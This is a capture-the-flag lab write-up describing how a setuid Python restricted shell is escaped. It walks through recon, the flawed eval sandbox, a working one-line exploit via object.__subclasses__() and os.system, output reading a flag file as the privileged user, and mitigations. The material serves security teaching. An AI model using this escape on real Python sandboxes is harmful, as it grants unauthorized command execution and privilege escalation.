# level07 — SUID Python restricted shell (pyjail) escape

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level07/snowcrash` — setuid `flag07`, mode `4750` |
| **Behind it** | `/opt/snowcrash/level07/jail.py` — invoked by the SUID binary as login shell |
| **Entry point** | Python sandbox REPL (`_jail_eval`) with incomplete builtin isolation |
| **Class** | Pyjail escape via class hierarchy inspection (`object.__subclasses__()`) |
| **Executed as** | `flag07` — `uid=2007(flag07)` |
| **Credential recovered** | `fiumuikeil8rung8ahcuiperb` (password for `level08`) |

---

## 2. Recon

When connecting to `level07` via SSH, the user is greeted with a restricted shell environment:

```
$ ssh -p 4242 level07@127.0.0.1
Password: wizelohxamaiuiia2uinaes4a
...
Session validator v2.1.4 — restricted access
You will never escape this
level07@snowcrash:~$ 
```

Checking `/etc/passwd` on the machine reveals the assigned login shell:
```
level07:x:1008:1010::/home/level07:/opt/snowcrash/level07/snowcrash
```

Examining `/opt/snowcrash/level07/`:
```
-rw-r-----  1 root   level07  9123 Jun  9 19:03 jail.py
-rw-r-----  1 root   level07 15176 Jun  9 19:03 prisonlib.pyc
-r-sr-x---  1 flag07 level07 16224 Jun  9 19:03 snowcrash
```

The executable `snowcrash` is **setuid `flag07`**, owned by `flag07` and executable by group `level07`. When executed on login, it spawns `jail.py` retaining effective privileges of `flag07`.

---

## 3. The Vulnerability

Inside `jail.py`, input commands are handled by a simulated shell dispatcher. If an input does not match simulated command builtins (`ls`, `cat`, `pwd`), it is passed to `_jail_eval()`:

```python
def _jail_eval(expr):
    try:
        code   = _real_compile(expr, "<session>", "eval")
        result = _real_eval(code, {"__builtins__": {}}, _JAIL_NS)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        try:
            code = _real_compile(expr, "<session>", "exec")
            _real_eval(code, {"__builtins__": {}}, _JAIL_NS)
        except Exception as exc:
            Validator.error(str(exc))
```

The script attempts to sandbox execution by clearing `__builtins__`:
```python
_b = __builtins__ if isinstance(__builtins__, dict) else vars(__builtins__)
for _name in ("__import__", "open", "exec", "eval", "compile",
              "breakpoint", "input", "dir", "type"):
    _b.pop(_name, None)
del _b
```

However:
1. **Python object hierarchy remains accessible:** Python's method resolution order (`MRO`) allows traversing from any object literal (such as `()`, `""`, or `[]`) back to the root `object` class via `.__class__.__base__`.
2. **`object.__subclasses__()` is intact:** Calling `().__class__.__base__.__subclasses__()` yields all classes loaded in the Python runtime.
3. **Module access via loaded class globals:** The class `_wrap_close` (from the standard `os` module) is loaded in runtime memory. Accessing its `__init__.__globals__` provides full access to the `os` module dictionary, including `os.system()`, bypassing the empty `__builtins__` sandbox completely.

---

## 4. Exploit

From the interactive session prompt:

```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == "_wrap_close"][0].__init__.__globals__["system"]("/usr/bin/id; /bin/ls -la /home/flag07; /bin/cat /home/flag07/.flag")
```

Execution flow:
1. `().__class__.__base__` accesses class `object`.
2. `.__subclasses__()` enumerates all loaded subclasses.
3. Filter searches for the `_wrap_close` class.
4. `__init__.__globals__` retrieves the global symbol table of module `os`.
5. `["system"](...)` executes arbitrary system commands with the privileges of the process (`euid=2007` - `flag07`).

---

## 5. Proof of Execution

```
level07@snowcrash:~$ [c for c in ().__class__.__base__.__subclasses__() if c.__name__ == "_wrap_close"][0].__init__.__globals__["system"]("/usr/bin/id; /bin/ls -la /home/flag07; /bin/cat /home/flag07/.flag")
uid=2007(flag07) gid=1010(level07) groups=1010(level07),1001(levelgroup)
total 24
drwxr-x---  2 flag07 flag07 4096 Jun  9 19:03 .
drwxr-xr-x 37 root   root   4096 Jun  9 19:04 ..
-rw-r--r--  1 flag07 flag07  220 Mar 31  2024 .bash_logout
-rw-r--r--  1 flag07 flag07 3771 Mar 31  2024 .bashrc
-r--------  1 flag07 flag07   26 Jun  9 19:03 .flag
-rw-r--r--  1 flag07 flag07  807 Mar 31  2024 .profile
fiumuikeil8rung8ahcuiperb
0
level07@snowcrash:~$ 
```

The recovered flag is:
```
fiumuikeil8rung8ahcuiperb
```

Validating access to `level08`:
```bash
ssh -p 4242 level08@127.0.0.1
# Password: fiumuikeil8rung8ahcuiperb
level08@snowcrash:~$ id
uid=1009(level08) gid=1011(level08) groups=1011(level08),1001(levelgroup),4008(blacksun)
```

---

## 6. Root Cause and Mitigation

- **Root Cause:** In Python, removing entries from `__builtins__` or passing `{"__builtins__": {}}` to `eval()` does not sandbox execution. Python's object model allows navigation across references, classes, and loaded modules. Furthermore, running an interactive Python interpreter directly inside a SetUID wrapper transfers elevated execution rights to the sandbox.
- **Mitigation:**
  - Do not use Python `eval()` / `exec()` as an execution sandbox for untrusted user inputs.
  - If sandboxing is required, run processes within kernel-level isolation primitives (Linux namespaces, cgroups, seccomp filters) and drop privileges immediately before interpreting user input.
